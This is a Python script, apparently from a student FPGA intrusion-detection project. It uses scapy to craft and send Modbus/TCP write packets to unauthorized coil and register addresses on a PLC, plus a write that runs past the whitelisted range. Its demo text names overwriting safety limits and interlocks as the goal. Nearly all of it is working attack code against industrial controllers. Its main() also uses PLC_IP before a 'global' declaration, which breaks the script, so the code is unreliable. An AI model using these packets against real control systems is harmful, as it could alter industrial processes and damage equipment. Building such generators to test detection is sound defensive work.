#!/usr/bin/env python3
"""
============================================================================
Command Injection Attack Generator
============================================================================
Purpose: Generate Modbus/TCP write commands to UNAUTHORIZED addresses
         to test IDS command injection detection
Author: Noe S Setenta Jr
Usage: python cmd_inject.py
============================================================================
"""

from scapy.all import *
import struct
import time
import argparse

# Configuration
PLC_IP = "192.168.1.10"
PLC_PORT = 502
SOURCE_IP = "192.168.1.100"
SOURCE_PORT = 50000

# Authorized ranges (matching FPGA whitelist)
COIL_AUTHORIZED = (0x0000, 0x00FF)
REG_AUTHORIZED = (0x0000, 0x00FF)

# UNAUTHORIZED addresses (outside whitelist)
UNAUTHORIZED_ADDRESSES = [
    0x0100,  # Just beyond coil range
    0x0200,  # Well beyond
    0xFFFF,  # Maximum address
    0x1000,  # Way out of range
    0x0500,  # Medium out of range
]

def create_write_coil_packet(trans_id, address, value=0xFF00):
    """FC=05 Write Single Coil to unauthorized address"""
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src="11:22:33:44:55:66")
    ip = IP(src=SOURCE_IP, dst=PLC_IP)
    tcp = TCP(sport=SOURCE_PORT, dport=PLC_PORT, flags="PA")
    
    mbap_header = struct.pack('>HHHB', trans_id, 0, 6, 0x01)
    pdu = struct.pack('>BHH', 0x05, address, value)
    
    packet = eth / ip / tcp / Raw(load=mbap_header + pdu)
    return packet

def create_write_register_packet(trans_id, address, value=0x1234):
    """FC=06 Write Single Register to unauthorized address"""
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src="11:22:33:44:55:66")
    ip = IP(src=SOURCE_IP, dst=PLC_IP)
    tcp = TCP(sport=SOURCE_PORT, dport=PLC_PORT, flags="PA")
    
    mbap_header = struct.pack('>HHHB', trans_id, 0, 6, 0x01)
    pdu = struct.pack('>BHH', 0x06, address, value)
    
    packet = eth / ip / tcp / Raw(load=mbap_header + pdu)
    return packet

def create_write_multiple_coils_packet(trans_id, address, quantity):
    """FC=0F Write Multiple Coils to unauthorized range"""
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src="11:22:33:44:55:66")
    ip = IP(src=SOURCE_IP, dst=PLC_IP)
    tcp = TCP(sport=SOURCE_PORT, dport=PLC_PORT, flags="PA")
    
    byte_count = (quantity + 7) // 8
    values = b'\xFF' * byte_count
    
    length = 7 + byte_count
    mbap_header = struct.pack('>HHHB', trans_id, 0, length, 0x01)
    pdu = struct.pack('>BHHB', 0x0F, address, quantity, byte_count) + values
    
    packet = eth / ip / tcp / Raw(load=mbap_header + pdu)
    return packet

def send_single_coil_attack(trans_id, address):
    """Attack: Write to unauthorized coil address"""
    print(f"\n[ATTACK] Write Single Coil (FC=05)")
    print(f"  Target address: 0x{address:04X}")
    print(f"  Authorized range: 0x{COIL_AUTHORIZED[0]:04X}-0x{COIL_AUTHORIZED[1]:04X}")
    
    if COIL_AUTHORIZED[0] <= address <= COIL_AUTHORIZED[1]:
        print(f"  ⚠️  WARNING: Address IS in range (not an attack!)")
    else:
        print(f"  ✓ Address OUT OF RANGE (attack!)")
    
    packet = create_write_coil_packet(trans_id, address)
    sendp(packet, verbose=False)
    print(f"  ✓ Packet sent - IDS should ALERT")

def send_single_register_attack(trans_id, address):
    """Attack: Write to unauthorized register address"""
    print(f"\n[ATTACK] Write Single Register (FC=06)")
    print(f"  Target address: 0x{address:04X}")
    print(f"  Authorized range: 0x{REG_AUTHORIZED[0]:04X}-0x{REG_AUTHORIZED[1]:04X}")
    
    if REG_AUTHORIZED[0] <= address <= REG_AUTHORIZED[1]:
        print(f"  ⚠️  WARNING: Address IS in range (not an attack!)")
    else:
        print(f"  ✓ Address OUT OF RANGE (attack!)")
    
    packet = create_write_register_packet(trans_id, address)
    sendp(packet, verbose=False)
    print(f"  ✓ Packet sent - IDS should ALERT")

def send_overflow_attack(trans_id):
    """
    Attack: Integer overflow vulnerability test
    Write multiple coils where range wraps around
    """
    print(f"\n[ATTACK] Integer Overflow Attempt")
    print(f"  Function: Write Multiple Coils (FC=0F)")
    print(f"  Start address: 0x00F0 (240)")
    print(f"  Quantity: 32 coils")
    print(f"  End address: 0x010F (272) - EXCEEDS 0x00FF!")
    print(f"  Attack goal: Bypass range check via overflow")
    
    packet = create_write_multiple_coils_packet(trans_id, 0x00F0, 32)
    sendp(packet, verbose=False)
    print(f"  ✓ Packet sent")
    print(f"  ✓ IDS overflow protection should DETECT this!")

def run_command_injection_suite():
    """Run comprehensive command injection test suite"""
    print("\n" + "="*70)
    print("COMMAND INJECTION ATTACK SUITE")
    print("="*70)
    print(f"Target: {PLC_IP}:{PLC_PORT}")
    print(f"Attack type: Unauthorized Address Write")
    print("="*70)
    
    trans_id = 2000
    
    # Test 1: Single coil attacks
    print("\n--- TEST 1: Single Coil Attacks ---")
    for addr in [0x0200, 0xFFFF]:
        send_single_coil_attack(trans_id, addr)
        trans_id += 1
        time.sleep(0.5)
    
    # Test 2: Single register attacks
    print("\n--- TEST 2: Single Register Attacks ---")
    for addr in [0x0150, 0x1000]:
        send_single_register_attack(trans_id, addr)
        trans_id += 1
        time.sleep(0.5)
    
    # Test 3: Overflow attack
    print("\n--- TEST 3: Overflow Protection Test ---")
    send_overflow_attack(trans_id)
    trans_id += 1
    time.sleep(0.5)
    
    print("\n" + "="*70)
    print("✓ Attack suite complete")
    print("  Check LEDR[3] - should light up (Command Injection)")
    print("  Check SignalTap - counter_cmd_alert should increment")
    print("="*70)

def demonstrate_command_injection():
    """Educational demonstration"""
    print("\n" + "="*70)
    print("DEMONSTRATION: Command Injection Attack")
    print("="*70)
    print("""
This attack attempts to write to UNAUTHORIZED memory addresses.

ATTACK SCENARIO:
An attacker sends FC=06 Write Single Register to address 0xFFFF
(which is outside the authorized range 0x0000-0x00FF)

POTENTIAL IMPACT:
1. Overwrite critical control parameters
2. Change safety limits (temperature, pressure)
3. Manipulate alarms or interlocks
4. Cause physical damage to equipment

DEFENSE (Your IDS):
- Whitelist of authorized address ranges
- Coils: 0x0000-0x00FF (256 coils)
- Registers: 0x0000-0x00FF (256 registers)
- Any write outside range → ALERT
- Overflow protection prevents wrap-around bypass

DEMONSTRATION:
""")
    
    input("Press Enter to send attack to 0xFFFF...")
    
    print("\n[*] Crafting malicious packet:")
    print("    Function Code: 0x06 (Write Single Register - VALID)")
    print("    Address: 0xFFFF (65535 - UNAUTHORIZED!)")
    print("    Value: 0x9999")
    print("    Authorized range: 0x0000-0x00FF")
    
    packet = create_write_register_packet(9999, 0xFFFF, 0x9999)
    
    print("\n[*] Sending attack packet...")
    sendp(packet, verbose=False)
    
    print("\n[*] Packet sent!")
    print("\n✓ EXPECTED IDS BEHAVIOR:")
    print("  1. Parser extracts FC=06, Address=0xFFFF")
    print("  2. FSM recognizes write command")
    print("  3. FSM checks: 0xFFFF >= 0x0000? YES")
    print("  4. FSM checks: 0xFFFF <= 0x00FF? NO → VIOLATION!")
    print("  5. FSM transitions to LOG_ALERT state")
    print("  6. alert_type = 10 (Command Injection)")
    print("  7. alert_valid pulses HIGH")
    print("  8. LEDR[3] lights up")
    print("  9. counter_cmd_alert increments")
    print("\n✓ Unauthorized write blocked in ~1.32 µs!")
    print("="*70)

def main():
    parser = argparse.ArgumentParser(
        description='Generate Command Injection attacks',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python cmd_inject.py                    # Run full attack suite
  python cmd_inject.py --demo             # Educational demo
  python cmd_inject.py --addr 0xFFFF      # Attack specific address
  python cmd_inject.py --overflow         # Test overflow protection
        """
    )
    
    parser.add_argument('--addr', type=lambda x: int(x, 0),
                       help='Target specific address (hex)')
    parser.add_argument('--overflow', action='store_true',
                       help='Test integer overflow protection')
    parser.add_argument('--demo', action='store_true',
                       help='Run educational demonstration')
    parser.add_argument('--target-ip', type=str, default=PLC_IP,
                       help=f'Target IP (default: {PLC_IP})')
    
    args = parser.parse_args()
    
    global PLC_IP
    PLC_IP = args.target_ip
    
    if args.demo:
        demonstrate_command_injection()
        return
    
    print("\n⚠️  IMPORTANT: Before running:")
    print("   1. Set SW[0] = 1 on DE1-SoC (ground_truth = attack)")
    print("   2. Start SignalTap capture in Quartus")
    print("   3. Watch LEDR[3] - should light up on detection")
    print("   4. Press Enter to begin attack...")
    input()
    
    try:
        if args.overflow:
            send_overflow_attack(3000)
        elif args.addr:
            send_single_register_attack(3000, args.addr)
        else:
            run_command_injection_suite()
    except KeyboardInterrupt:
        print("\n\n[!] Interrupted by user")
    except Exception as e:
        print(f"\n[!] Error: {e}")
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    main()